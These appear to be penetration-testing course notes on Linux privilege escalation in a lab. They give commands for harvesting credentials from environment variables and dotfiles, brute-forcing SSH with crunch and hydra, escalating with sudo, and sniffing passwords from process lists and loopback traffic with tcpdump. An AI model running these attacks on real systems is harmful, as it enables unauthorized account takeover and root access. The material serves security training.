
## 🔐 18.2. Exposed Confidential Information

### 🎯 Learning Objectives
- Understand user history files
- Harvest credentials from user trails
- Extract sensitive info from system-level artifacts

---

### 📁 18.2.1. Inspecting User Trails

#### 🧠 Why:
- Dotfiles (`.bashrc`, `.bash_history`, etc.) often contain **hardcoded credentials** or valuable operational clues.
- Always go for low-hanging fruit first!

---

#### 🗂️ Environment Variables
```bash
env
```

📌 Example Output:
```bash
SCRIPT_CREDENTIALS=lab
```

📂 Check `.bashrc`:
```bash
cat ~/.bashrc
```

📌 Example:
```bash
export SCRIPT_CREDENTIALS="lab"
```

---

### 🔐 Root Priv Escalation via Leaked Env Var
```bash
su - root
# Password: lab

whoami
# root ✅
```

---

### 👥 Brute Force Another User (e.g. `eve`) with Derived Wordlist

#### 🔤 Generate wordlist from leaked password pattern
```bash
crunch 6 6 -t Lab%%% > wordlist
```

📌 Example:
```bash
Lab000
Lab001
Lab002
...
```

---

### 🧨 Brute-force SSH Login with Hydra
```bash
hydra -l eve -P wordlist 192.168.50.214 -t 4 ssh -V
```

📌 Example Output:
```bash
[22][ssh] host: 192.168.50.214   login: eve   password: Lab123
```

---

### ✅ SSH Into Discovered User Account
```bash
ssh eve@192.168.50.214
# Password: Lab123
```

---

### 🔼 Privilege Escalation via Sudo Access
```bash
sudo -l
```

📌 Output:
```
User eve may run the following commands on debian-privesc:
    (ALL : ALL) ALL
```

➡️ Gain root:
```bash
sudo -i
whoami
# root ✅
```

---

### 🧠 Key Takeaways:
- **Env vars** like `SCRIPT_CREDENTIALS` can contain creds.
- Always check `.bashrc`, `.bash_profile`, `.bash_history`.
- **Low-effort enumeration can yield root** in under 5 minutes.
- Brute-force + SSH + `sudo -l` = Win path 🏁

---

### 🧰 Tools Used
- `env`
- `cat ~/.bashrc`
- `crunch`
- `hydra`
- `ssh`
- `sudo -l`

---

## 🔍 18.2.2. Inspecting Service Footprints

### 🎯 Learning Objectives
- Enumerate root/system processes for leaked credentials
- Inspect system daemons and automation tasks
- Use packet sniffing to extract sensitive data

---

### 🔍 Inspect Running Processes for Credential Leakage

Use `watch` + `ps` to monitor real-time process execution for any password-related keywords:

```bash
watch -n 1 "ps -aux | grep pass"
```

📌 Example Output:
```
root 16880 sshpass -p 'Lab123' ssh -t eve@127.0.0.1 'sleep 5; exit'
```

✅ **Credential (`Lab123`) found in live process args**
- **sshpass** often leaks creds in plaintext
- Root context doesn’t block read access to process table!

---

### 📡 Network-Based Enumeration — `tcpdump`

Check if `tcpdump` is available via `sudo`:
```bash
sudo -l
```

✅ If allowed, sniff traffic for keywords (e.g. "pass"):

```bash
sudo tcpdump -i lo -A | grep "pass"
```

📌 Example Output:
```
user:root,pass:lab
```

🧠 Notes:
- `-i lo` targets loopback interface (localhost)
- `-A` dumps in ASCII for easy reading
- Useful for intercepting scripts or API traffic

---

### 🧠 Key Takeaways

- **ps aux** lets you inspect live memory, even root’s process args
- Look for suspicious automation: `cron`, `watch`, `sh -c`, `sshpass`, etc.
- **tcpdump** may yield plaintext credentials over loopback (internal automation)

---

### 🧰 Tools Used
- `ps -aux`
- `watch`
- `grep`
- `sudo tcpdump`

---

### ⚠️ Pro Tip:
Always scan for:
- Hardcoded credentials in automation
- Overprivileged users running diagnostic tools
- Services calling scripts with sensitive args

Next up: 🔓 misconfigured file permissions for privilege escalation.

